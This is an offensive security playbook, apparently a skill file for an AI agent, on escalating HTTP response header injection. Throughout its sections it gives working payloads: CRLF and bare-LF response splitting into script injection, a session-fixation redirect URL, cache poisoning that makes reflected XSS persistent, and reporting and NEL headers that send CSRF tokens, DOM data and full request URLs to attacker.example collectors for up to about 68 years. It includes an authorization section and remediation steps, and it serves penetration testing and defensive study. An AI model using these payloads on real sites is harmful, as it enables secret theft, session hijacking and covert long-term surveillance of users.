---
name: response-header-injection
description: "Escalate authorized-test response header injection (CRLF/LF) beyond open redirect: browser-split parser quirks, reporting-header secret exfiltration, persistent NEL request logging, No-Vary-Search cache poisoning, Clear-Site-Data session fixation, and compression-driven XSS past HTML escaping."
tags: [web, header-injection, crlf, xss, cache-poisoning, exfiltration, nel, session-fixation, browser]
triggers: [crlf, response splitting, header injection, "%0d%0a", "%0a", no-vary-search, clear-site-data, nel, report-to, content-encoding, connection-allowlist]
appendices:
  compression-xss: references/compression-xss.md
---

# Response Header Injection Escalation Playbook

Distilled from PortSwigger Research: *"What damage can you do with response header injection?"* (Gareth Heyes, 2026-12-17). Core thesis: header injection is NOT a low-impact bug — one controllable header can silently exfiltrate secrets, poison the browser cache, fix sessions, plant a client-side logger lasting ~68 years, and get XSS past correct HTML escaping via compression. Never close a header-injection finding as "minor" before walking this ladder.

## 1. Scope & Authorization
- **Authorized targets only** (engagement scope, CTF, in-scope bug bounty). These techniques exfiltrate victim data and persist in victim browsers — treat as high-impact, obtain explicit approval before touching other users' sessions.
- Verify the technique's browser matrix on a local reproduction first; report unverified browser behavior as unverified.
- Cross-reference `ctf-pentest`/`cyber` skills for OOB listener (`mux_session`) and evidence-ledger discipline.

## 2. Confirm the Primitive
1. **Find sinks**: redirect params echoed into `Location`, user input into `Set-Cookie` values, filename-driven `Content-Disposition`, `Referer`/`User-Agent`/path echoed into response headers, custom-header passthrough endpoints, error pages.
2. **Inject markers, both encodings**: try `%0d%0aX-Test:%201` (CRLF) AND `%0aX-Test:%201` (bare LF). Confirm via a separate header line in the raw response (`curl -i`, never the browser devtools alone).
3. **Version constraint**: header-line splitting only applies to **HTTP/1.1** — HTTP/2 and HTTP/3 reject newlines in header values. Force HTTP/1.1 (`curl --http1.1`) if the front-end negotiates h2.
4. **Firefox needs no `\r`**: Firefox splits header lines on a bare `\n` (with or without `\r`), ends headers at an empty line, and silently skips malformed lines. A `\r\n`-only filter passes `%0a`-only payloads:
   ```
   %0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
   ```
   Note `%20` after the colon: some servers collapse whitespace; encode it.
5. Record which characters survive (`\r`, `\n`, both, neither) — this gates every technique below.

## 3. Escalation Matrix (impact ladder)
| # | Technique | Browser | Key prerequisites | Impact |
|---|-----------|---------|-------------------|--------|
| 1 | Bare-LF split + body control | Firefox | HTTP/1.1, `%0a` survives | Full response-body control → XSS |
| 2 | `Link: <data:text/css,...>` | Firefox | `rel=StyleSheet` honored | CSS injection → defacement/dangling-markup exfil |
| 3 | `Content-Type` override | Chrome | header lands after server's | Sniff-style XSS on JSON/error bodies |
| 4 | `Clear-Site-Data` + `Set-Cookie` | Safari | HTTPS, quoted values | Session fixation / login CSRF |
| 5 | `No-Vary-Search` + `Cache-Control` | Chrome | reflected XSS on same path | Reflected → stored XSS (survives restart) |
| 6 | CSP `report-sample` / Trusted Types RO | Chrome/Firefox/Safari | `Reporting-Endpoints` | Silent exfil of inline secrets & runtime DOM data (40-char samples) |
| 7 | `Connection-Allowlist-Report-Only` | Chrome | HTTPS page + collector | Every request URL (incl. query secrets) reported |
| 8 | `Report-To` + `NEL` | Chrome | HTTPS, no cert errors, no proxy | Persistent per-origin request logger, ~68 years |
| 9 | `Content-Encoding` compression XSS | Chrome/Firefox/Safari | escaped-but-controlled body | XSS past `htmlspecialchars` (see appendix) |

Work top-down by (prerequisites met → impact), not by order found.

## 4. Quick Wins
- **CSS injection (Firefox)** — one header, no body control needed:
  ```
  Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"
  ```
  Any CSS-injection follow-up (attribute selectors, `@import` chains, Frag-style exfil) applies.
- **Content-Type override (Chrome)** — Chrome joins ALL `Content-Type` headers into one comma-separated string and uses the last parseable value:
  - Your line lands AFTER the server's → inject `Content-Type: text/html` and it wins outright.
  - Your line lands BEFORE the server's → inject `Content-Type: text/html;x="` — Chrome's MIME parser accepts an unclosed quote, swallowing the server's later `application/json` into a parameter value.
  - Page already HTML but escaped → inject `Content-Type: text/html; charset=ISO-2022-JP` style charset confusion; the charset carries over to the server's matching value and can break the escaping.

## 5. Session Fixation via Clear-Site-Data (Safari)
`Set-Cookie` alone often fails fixation (more-specific `Path` cookies survive; `Domain=` scoping; localStorage tokens untouched). `Clear-Site-Data` wipes the slate first:
```
/redirect?next=%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
```
- Safari honors it **only over HTTPS**, and values **must be quoted** (`"cookies"`, `"storage"`).
- Clearing vs. cookie-storage ordering within one response is not guaranteed — the reliable variant uses **two responses**: one carrying `Clear-Site-Data`, a second request (or sibling subdomain) setting the cookie.
- Outcome: victim logged out + storage cleared; on re-login either the pre-login ID becomes their session (fixation) or they work inside the attacker account (login CSRF).

## 6. Reflected → Stored XSS via No-Vary-Search (Chrome)
Chrome's HTTP cache normally keys on the exact URL. Inject on a reflected-XSS path:
```
No-Vary-Search: params
Cache-Control: max-age=3600
```
plus the XSS payload in the query. The cached response is then served for the same path with **any** query string, surviving browser restarts — reflected XSS becomes stored without the server seeing another request.
- **Cache-key caveat**: the key includes whether the navigation was a cross-site top-level navigation. Plant the entry via a **cross-site navigation** (attacker page linking to the target) to poison later arrivals from other sites (email, social); typed-in and same-site visits are unaffected.

## 7. Secret Exfiltration via Reporting Headers
Base header for all of these — point reports at your collector:
```
Reporting-Endpoints: ep="https://attacker.example/collect"
```
- **Inline scripts & handlers (Chrome/Safari/Firefox)** — report-only CSP blocks nothing but samples the first 40 chars of every inline `<script>` and event handler, exactly where CSRF tokens and secrets live:
  ```
  Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep
  ```
- **Runtime DOM data (Chrome/Firefox/Safari)** — report-only Trusted Types reports every string the page's own code passes to a DOM injection sink (sink name + first 40 chars). Captures names, emails, IBANs rendered at runtime with **no XSS at all**; SPAs rendering via `innerHTML` leak a steady stream:
  ```
  Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep
  ```
- **Every request the page makes (Chrome)** — empty allowlist in report-only mode blocks nothing but reports every connection (images, scripts, fetch, forms, WebSockets) with the full request URL AND the full document URL including query strings:
  ```
  Connection-Allowlist-Report-Only: ();report-to=ep
  ```
  HTTPS required for both page and endpoint; the report upload is cross-origin with a CORS preflight and is not blocked by the page's own allowlist.
- Collector: run an HTTPS endpoint answering `OPTIONS` (CORS preflight) and `POST`; use the `mux_session` listener pattern from `ctf-pentest` §4 rather than a bare `nc -lvnp`.

## 8. Persistent Client-Side Logger via NEL (Chrome)
Reporting headers die with the page. Network Error Logging persists a per-origin **policy** in the browser from a single response:
```
Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
```
Critical fields:
- `max_age: 2147483647` — largest signed-32-bit value Chrome accepts (~68 years); no other cap. `Report-To`'s `max_age` must be long too or the endpoint group expires first.
- `success_fraction: 1.0` — reports every **successful** request (default `0.0` reports only failures). This is the line that turns an error logger into a full request logger.
- `failure_fraction: 1.0` — every failed request (default).
- `include_subdomains` only adds DNS-failure reports — leave `false`.

Each report carries the full request URL **including query strings** (reset tokens, `access_token=` in URLs), referrer, method, status, server IP, protocol, timing, UA — on any page, across restarts, without the header ever appearing again. No request bodies or cookies.
- Requirements: HTTPS with no certificate errors, not received through a proxy, HTTPS collector answering the CORS preflight.
- Cleanup (also the victim-side remediation): the site sending its own `NEL` header / `max_age=0`, `Clear-Site-Data: "cache"`-class clears, or clearing browsing data. In practice almost nobody sends NEL, so the policy sticks.

## 9. XSS Past Escaping via Content-Encoding
When the body is correctly escaped (`htmlspecialchars` etc.) but you control a header: inject `Content-Encoding: gzip|deflate|br` — the browser decompresses before parsing, and the escaping was applied to the **compressed** bytes, which need not contain a single `<`.
- Browsers affected: Chrome, Safari, Firefox. Full method (decoder leniency quirks, brotli byte-avoidance encoding, deflate fixed-Huffman alignment gadgets, prefix feasibility table, verification workflow): load the appendix
  `skill_load(name="response-header-injection", section="appendix", appendix_name="compression-xss")`.
- Debug aid: an unknown encoding anywhere in the list switches decoding off entirely — useful to A/B whether decoding is happening.

## 10. Evidence & Reporting
- For every escalated technique, capture: raw HTTP/1.1 request/response pair showing the injected header, the victim-side effect (report received at collector, cached payload replay, fixed session), and browser + version matrix.
- Severity: exfiltration/persistence techniques (§7–§9) justify high/critical on authenticated surfaces; cache poisoning and fixation scale with session value. Do not downgrade to "header injection, minor".

## 11. Fix Guidance (audit engagements)
1. Reject/encode CR (`%0D`) and LF (`%0A`, bare) — and raw `0x0A` — before any user-derived value reaches a response header; block on both, not CRLF pairs only.
2. Use framework header-setting APIs that throw on invalid characters instead of string concatenation into the status/header block.
3. Prefer HTTP/2+ end-to-end (reject h1 downgrade at the edge) — it structurally forbids newlines in header values.
4. Send your own `NEL: {"max_age":0}` / `Report-To` hygiene on HTTPS origins to deny persistent-policy planting; consider `Clear-Site-Data` on logout.
5. Keep secrets out of URLs (query strings) — NEL and Connection-Allowlist reports are only as damaging as what the URL carries.
